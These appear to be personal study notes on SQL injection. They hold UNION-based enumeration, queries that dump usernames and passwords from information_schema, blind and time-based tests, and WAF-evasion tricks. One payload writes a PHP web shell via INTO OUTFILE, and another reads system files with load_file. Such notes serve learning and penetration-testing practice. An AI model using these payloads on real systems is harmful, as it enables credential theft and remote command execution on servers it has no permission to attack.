[[Programing/sql|sql]]
https://portswigger.net/web-security/sql-injection/cheat-sheet
```sql
$query = "select * from users where username = '$user' and password = '$pass'";
```



## Columon Enumerate
**order by N**   `add numbers untle u found an error`
 **union select 1,2,3,4**  `every num represent col 1,4 col 1 and 2` 
### Finding columns with a useful data type
 ```sql
 category='1' union select 'a',null,null -- if ther is error replace a with number 1 , repeate to every col 
			 UNION SELECT NULL,'a',NULL--  
			 UNION SELECT NULL,NULL,'a'--  
 
 category='1' union select 2,'F7aYRC',1 --
 ```
## Extracting data
### Version

| Microsoft, MySQL | `SELECT @@version`        |
| ---------------- | ------------------------- |
| Oracle           | `SELECT * FROM v$version` |
| PostgreSQL       | `SELECT version()`        |
union  select 1, 2, @@version  
or version() / database() /user()  `The database is soaq`
```sql
--NULL as value
id=-1 union select id,usern,2,keyp from users limit 6,1 --+ showing the user num 7 
```
## Dumping DB
the sentacs is diffrent from DB to another `oracle ,PostgreSQL`
```sql
--------------after geting the database name , we want the tables
select table_name from information_schema.tables where table_schema='soaq' ;
select 1,2,3,table_name from information_schema.tables where table_schema='soaq'--+ url + limit 

------------- to get the columons name-----------------------
SELECT column_name FROM information_schema.columns WHERE table_schema='soaq';
--------------Retrieving multiple values--------  use null before conca
SELECT 1,2,3,group_concat(column_name) FROM information_schema.columns WHERE table_schema='soaq'--+
UNION SELECT username || '~' || password FROM users-- for oracle and postgresql
-------------to specify a table
id=-1 union SELECT 1,2,3,group_concat(username, ':', password) FROM information_schema.columns WHERE table_schema='soaq' and table_name='users'--+
------------table Informaton
union select id,usern,pass,key from users limit 1.1 --+
id=1-union select id,pass,keyp,usern from users limit 0,1 --+

```



```sql
--showing table name 'users' 
id=-1 union select 1,2,3,table_name from information_schema.tables where table_schema='soaq' --+
```
## From SQL Injection to Code Execution
```sql
http://10.11.0.22/debug.php?id=1 union all select 1, 2, load_file('C:/Windows/System32
/drivers/etc/hosts')

http://10.11.0.22/debug.php?id=1 union all select 1, 2, "<?php echo shell_exec($_GET['
cmd']);?>" into OUTFILE 'c:/xampp/htdocs/backdoor.php'
"<?php echo shell_exec($_GET['
cmd']);?>" into OUTFILE '/var/www/html/soaq/cmd.php'
```
attention it can be xss to 
## How to Exploit
**Can be in HTTP Headers**
**Detect it :** (`' " \`) `administrator'--``

**Comment :** `-- # /**/ -- with space
`
`requests delete spaces so :`
**GET** : `--+`    as `+` will be space.f
**POST**: `-- - | --`
## SQL Types

- Time based
 ### Blind SQL
```sql
--Error based SQL 
--Time based
id='2' and sleep(1)
--Boolean based SQL  
id='1' and 'a'='a' --TRUE
id='1' and 'N'='a' --FALSE
id='1' and substring('ahmed',1,1)='a' --TRUE this how the know the database names in BLIND

```
## Evasion techniques
- Auth Bypass
- where = having
- WAF
```sql
--if WAF ban or 1=1 use
Or 2>1 
Or 'ahmed' > 'a'
/*!12345order*/by 3
EXEC('sel'+'ect')
search more
/**or/**1/**=/**1/**/    for spaces
VAriables

```
- Encoding 